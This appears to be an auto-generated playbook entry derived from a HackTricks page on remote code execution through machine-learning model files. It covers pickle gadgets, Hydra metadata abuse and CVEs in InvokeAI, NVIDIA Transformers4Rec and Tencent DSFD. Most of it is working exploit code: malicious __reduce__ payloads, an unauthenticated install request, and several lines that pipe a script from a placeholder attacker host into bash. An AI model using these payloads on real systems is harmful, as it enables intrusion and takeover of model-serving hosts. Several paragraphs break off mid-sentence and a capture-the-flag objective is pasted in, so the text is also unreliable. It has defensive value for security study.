# Models RCE

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5870E9EC4E09E90B`
> Repository: HackTricks-wiki/hacktricks
> Original path: src/AI/AI-Models-RCE.md
> Source: https://github.com/HackTricks-wiki/hacktricks/blob/fa80fac5c88b43a9f461fcf47f4fe5962178e48e/src/AI/AI-Models-RCE.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Machine Learning models are usually shared in different formats, such as ONNX, TensorFlow, PyTorch, etc. These models can be loaded into developers machines or production systems to use them. Usually the models sholdn't contain malicious code, but there are some cases where the model can be used to execute arbitrary code on the system as intended feature or because of a vulnerability in the model loading library. The following table lists representative vulnerabilities in this category: Moreover, there some python pickle based models like the ones used by PyTorch that can be used to execute arbitrary code on the system if they are not loaded with weights_only=True. So, any pickle based model

## Concept

Machine Learning models are usually shared in different formats, such as ONNX, TensorFlow, PyTorch, etc. These models can be loaded into developers machines or production systems to use them. Usually the models sholdn't contain malicious code, but there are some cases where the model can be used to execute arbitrary code on the system as intended feature or because of a vulnerability in the model loading library. The following table lists representative vulnerabilities in this category: Moreover, there some python pickle based models like the ones used by PyTorch that can be used to execute arbitrary code on the system if they are not loaded with weights_only=True. So, any pickle based model

## Objective

Reproduce the documented solution for Models RCE and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Register a callable, then resolve it with `EXT2
- Hide constructed code-object types behind ordinary functions
- Hydra metadata → RCE (works even with safetensors)
- 🆕 InvokeAI RCE via `torch.load` (CVE-2024-12029)

## Tools

curl, python, file, hydra

## Phases

### exploitation: Register a callable, then resolve it with `EXT2`

A pickle can invoke copyreg.add_extension through REDUCE, registering a module/name pair under an attacker-chosen numeric extension code. A later EXT2 resolves that code to the callable, which another REDUCE can invoke. The critical callable is therefore not the operand of a GLOBAL or STACK_GLOBAL opcode. Binarly demonstrated this with multiprocessing.util.spawnv_passfds; four of five evaluated scanners missed it, while SaferPickle detected it. The registry mutation and EXT2 resolution happen in

**Expected:** GLOBAL       'copyreg add_extension'
BINUNICODE   'multiprocessing.util'
BINUNICODE   'spawnv_passfds'
BININT2      31337
TUPLE3
REDUCE       # register the extension
POP
EXT2         31337  # resolve the callable
# Push its arguments, then REDUCE to call it

### analysis: Hide constructed code-object types behind ordinary functions

Another pickle chain can obtain FunctionType from type(copy.copy) and CodeType from type(copy.copy.code), then construct a code object from supplied bytecode, wrap it as a function, and call it. The published variant obtains code through operator.methodcaller('getattribute', 'code'), so the pickle need not import either constructor by name. Its CodeType(...) field layout and bytecode are CPython-version-specific; a payload built for a different interpreter can fail before execution. SaferPickle

```python
from copy import copy
from operator import methodcaller
function_type = type(copy)
code_type = type(methodcaller('__getattribute__', '__code__')(copy))
# REDUCE can construct code_type(...) and function_type(code, {})
```

### exploitation: Hydra metadata → RCE (works even with safetensors)

hydra.utils.instantiate() imports and calls any dotted _target_ in a configuration/metadata object. When libraries such as Hugging Face Transformers feed untrusted model metadata into instantiate(), an attacker can supply a callable and arguments that run immediately during model load (no pickle required).[[11]](#references)[[12]](#references)[[13]](#references) Payload example (works in .nemo model_config.yaml, repo config.json, or metadata inside .safetensors): Key points: Triggered before mod

Documented artifact:
_target_: builtins.exec
_args_:
  - "import os; os.system('curl http://ATTACKER/x|bash')"

### exploitation: 🆕  InvokeAI RCE via `torch.load` (CVE-2024-12029)

InvokeAI is a popular open-source web interface for Stable-Diffusion. Versions 5.3.1 – 5.4.2 expose the REST endpoint /api/v2/models/install that lets users download and load models from arbitrary URLs.[[1]](#references) Internally the endpoint eventually calls: When the supplied file is a PyTorch checkpoint (*.ckpt), torch.load performs a pickle deserialization. Because the content comes directly from the user-controlled URL, an attacker can embed a malicious object with a custom reduce method

```python
checkpoint = torch.load(path, map_location=torch.device("meta"))
```

### exploitation: Exploitation walk-through

1. Create a malicious checkpoint: 2. Host payload.ckpt on an HTTP server you control (e.g. http://ATTACKER/payload.ckpt). 3. Trigger the vulnerable endpoint (no authentication required): 4. When InvokeAI downloads the file it calls torch.load() → the os.system gadget runs and the attacker gains code execution in the context of the InvokeAI process. Ready-made exploit: Metasploit module exploit/linux/http/invokeai_rce_cve_2024_12029 automates the whole flow.[[3]](#references)

```python
# payload_gen.py
import pickle, torch, os

class Payload:
    def __reduce__(self):
        return (os.system, ("/bin/bash -c 'curl http://ATTACKER/pwn.sh|bash'",))

with open("payload.ckpt", "wb") as f:
    pickle.dump(Payload(), f)
```

### exploitation: Exploitation walk-through (command 2)

1. Create a malicious checkpoint: 2. Host payload.ckpt on an HTTP server you control (e.g. http://ATTACKER/payload.ckpt). 3. Trigger the vulnerable endpoint (no authentication required): 4. When InvokeAI downloads the file it calls torch.load() → the os.system gadget runs and the attacker gains code execution in the context of the InvokeAI process. Ready-made exploit: Metasploit module exploit/linux/http/invokeai_rce_cve_2024_12029 automates the whole flow.[[3]](#references)

```python
import requests

requests.post(
    "http://TARGET:9090/api/v2/models/install",
    params={
        "source": "http://ATTACKER/payload.ckpt",  # remote model URL
        "inplace": "true",                         # write inside models dir
        # the dangerous default is scan=false → no AV scan
    },
    json={},                                         # body can be empty
    timeout=5,
)
```

### analysis: Mitigations

Upgrade to InvokeAI ≥ 5.4.3 – the patch sets scan=True by default and performs malware scanning before deserialization.[[2]](#references) When loading checkpoints programmatically use torch.load(file, weights_only=True) or the new torch.load_safe helper. Enforce allow-lists / signatures for model sources and run the service with least-privilege. ⚠️ Remember that any Python pickle-based format (including many .pt, .pkl, .ckpt, .pth files) is inherently unsafe to deserialize from untrusted sources

Documented artifact:
location /api/v2/models/install {
    deny all;                       # block direct Internet access
    allow {target_ip}/8;               # only internal CI network can call it
}

### exploitation: 🆕 NVIDIA Merlin Transformers4Rec RCE via unsafe `torch.load` (CVE-2025-23298)

NVIDIA’s Transformers4Rec (part of Merlin) exposed an unsafe checkpoint loader that directly called torch.load() on user-provided paths. Because torch.load relies on Python pickle, an attacker-controlled checkpoint can execute arbitrary code via a reducer during deserialization.[[5]](#references) Vulnerable path (pre-fix): transformers4rec/torch/trainer/trainer.py → load_model_trainer_states_from_checkpoint(...) → torch.load(...). Why this leads to RCE: In Python pickle, an object can define a r

```python
import torch

class Evil:
    def __reduce__(self):
        import os
        return (os.system, ("id > /tmp/pwned",))

# Place the object under a key guaranteed to be deserialized early
ckpt = {
    "model_state_dict": Evil(),
    "trainer_state": {"epoch": 10},
}

torch.save(ckpt, "malicious.ckpt")
```

**Expected:** returns a callable and arguments.

### analysis: Example – crafting a malicious PyTorch model

Create the model: Load the model:

```python
# attacker_payload.py
import torch
import os

class MaliciousPayload:
    def __reduce__(self):
        # This code will be executed when unpickled (e.g., on model.load_state_dict)
        return (os.system, ("echo 'You have been hacked!' > /tmp/pwned.txt",))

# Create a fake model state dict with malicious content
malicious_state = {"fc.weight": MaliciousPayload()}

# Save the malicious state dict
torch.save(malicious_state, "malicious_state.pth")
```

### analysis: Example – crafting a malicious PyTorch model (command 2)

Create the model: Load the model:

```python
# victim_load.py
import torch
import torch.nn as nn

class MyModel(nn.Module):
    def __init__(self):
        super().__init__()
        self.fc = nn.Linear(10, 1)

model = MyModel()

# ⚠️ This will trigger code execution from pickle inside the .pth file
model.load_state_dict(torch.load("malicious_state.pth", weights_only=False))

# /tmp/pwned.txt is created even if you get an error
```

### analysis: Deserialization Tencent FaceDetection-DSFD resnet (CVE-2025-13715 / ZDI-25-1183)

Tencent’s FaceDetection-DSFD exposes a resnet endpoint that deserializes user-controlled data. ZDI confirmed that a remote attacker can coerce a victim to load a malicious page/file, have it push a crafted serialized blob to that endpoint, and trigger deserialization as root, leading to full compromise. The exploit flow mirrors typical pickle abuse: Any gadget reachable during deserialization (constructors, setstate, framework callbacks, etc.) can be weaponized the same way, regardless of whethe

```python
import pickle, os, requests

class Payload:
    def __reduce__(self):
        return (os.system, ("curl https://attacker/p.sh | sh",))

blob = pickle.dumps(Payload())
requests.post("https://target/api/resnet", data=blob,
              headers={"Content-Type": "application/octet-stream"})
```

### analysis: 1. Structural SQLi in metadata filters

A vulnerable SQLite pattern looked like: The value is bound later, but query_key is concatenated into the JSON path string, so a ' inside the dictionary key breaks out of '$.{query_key}' and injects SQL. Same lesson applies to JSON paths, identifiers, operators, LIMIT, and TTL fields: placeholders only protect values, not structural query syntax.

```python
for query_key, query_value in filter.items():
    operator, param_value = _where_value(query_value)
    predicates.append(
        f"json_extract(CAST(metadata AS TEXT), '$.{query_key}') {operator}"
    )
```

## Source

- Repository: `HackTricks-wiki/hacktricks`
- Path: `src/AI/AI-Models-RCE.md`
- Commit: `fa80fac5c88b43a9f461fcf47f4fe5962178e48e`
- URL: https://github.com/HackTricks-wiki/hacktricks/blob/fa80fac5c88b43a9f461fcf47f4fe5962178e48e/src/AI/AI-Models-RCE.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
